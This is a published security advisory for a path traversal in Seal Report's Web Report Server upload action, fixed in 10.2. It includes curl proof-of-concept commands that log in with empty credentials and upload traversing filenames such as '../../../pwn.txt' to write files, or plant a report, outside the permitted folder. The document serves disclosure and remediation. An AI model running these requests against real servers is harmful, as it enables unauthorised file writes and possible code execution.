---
title: Path traversal in Web Report Server file upload
summary: A file name with ../ in it lets anyone who can upload to one folder write files anywhere the Web Report Server can, including report folders they've no rights on and config files.
ghsa: GHSA-wgj2-p45w-v5mr
repo: ariacom/Seal-Report
severity: high
cwes: [CWE-22]
ecosystem: self-hosted
packages:
  - { name: Seal Report Web Report Server, affected: '<= 10.1', patched: '10.2' }
fixes:
  - https://github.com/ariacom/Seal-Report/commit/93c68988e8637e95dfced8cf8ef1f22424ef8991
credits:
  - { login: NotAFlightRisk, role: reporter }
  - { login: ariacom, role: remediation_developer }
timeline:
  - { date: 2026-10-05, event: reported }
  - { date: 2026-10-05, event: triaged }
  - { date: 2026-10-05, event: patched }
  - { date: 2026-10-08, event: released, note: '10.2' }
  - { date: 2026-10-09, event: published }
links:
  - { label: 10.2 release notes, url: 'https://github.com/ariacom/Seal-Report/releases/tag/v10.2' }
---

## Summary

The Web Report Server's file-upload action trusts the multipart filename, so a user who can upload to any folder can write a file anywhere the server process can reach. `SWUploadFile` (`HomeControllerSWI.cs`) takes the uploaded `file.FileName` straight into `Path.Combine(folder.GetFullPath(), file.FileName)` and then `File.Create`, with no sanitising, so a filename like `../../../x.txt` escapes the target folder. Uploading is a non-design capability (a files-only shared folder, an upload-enabled personal folder, or the shipped Default Group's `~/Logs`), so this is reachable by a user with no report-design rights.

## Proof of concept

Stood up Seal Report 10.1 from source (`dotnet SealWebServer.dll`) against the bundled repository, default `Security.xml`.

```sh
# 1. Log in with no credentials -> the shipped script maps an empty user to the Default Group
curl -c jar -X POST host/SWILogin --data-urlencode user= --data-urlencode password=
#    -> {"group":"Default Group", ... ,"sessionId":"<SID>"}

# 2. The Default Group's ~/Logs folder has upload rights (a files-only repository folder, not a report tree)
# 3. Upload a file whose name traverses out of it
curl -b jar -X POST host/SWUploadFile \
  -F sessionId=<SID> -F path=~/Logs \
  -F 'file=@payload;filename=../../../pwn.txt'
#    -> {"Status":true,"Message":"The file has been uploaded."}
```

`pwn.txt` is written three levels above the repository root. A plain filename lands inside `~/Logs` as intended, so the folder confinement is the control being bypassed. The same request with `filename=../Reports/x.srex` plants a report into the shared Reports tree.

## Impact

An attacker with an upload-capable folder writes arbitrary files outside their folder, anywhere the server account can write. Planting a `.srex` report into the shared Reports tree hands it to a privileged designer or the scheduler, whose Razor execution then runs as that principal; overwriting repository config, security or data files is equally reachable. Every other file and folder mutator in the controller (create/rename/move folder, create shortcut) already rejects `..` via `FileHelper.HasInvalidFileNameChars(Path.GetFileName(...))`; only `SWUploadFile` omits it, so the one-line fix is to apply the same check (and `Path.GetFileName`) to `file.FileName`.

The exposure depends on the security configuration: if the server accepts users without credentials (for example the "No Security" provider) and their group has an upload-enabled folder, the issue is reachable without credentials.

## Patches

Fixed in Seal Report 10.2 (commit 93c68988). The file name is reduced to its name part, checked with the same rules as the other file operations, and the final path is verified to be inside the destination folder.

## Workarounds

If the upgrade to 10.2 cannot be done immediately, remove the upload right from all the folders of the security groups (Server Manager, Security configuration), including the personal folders.
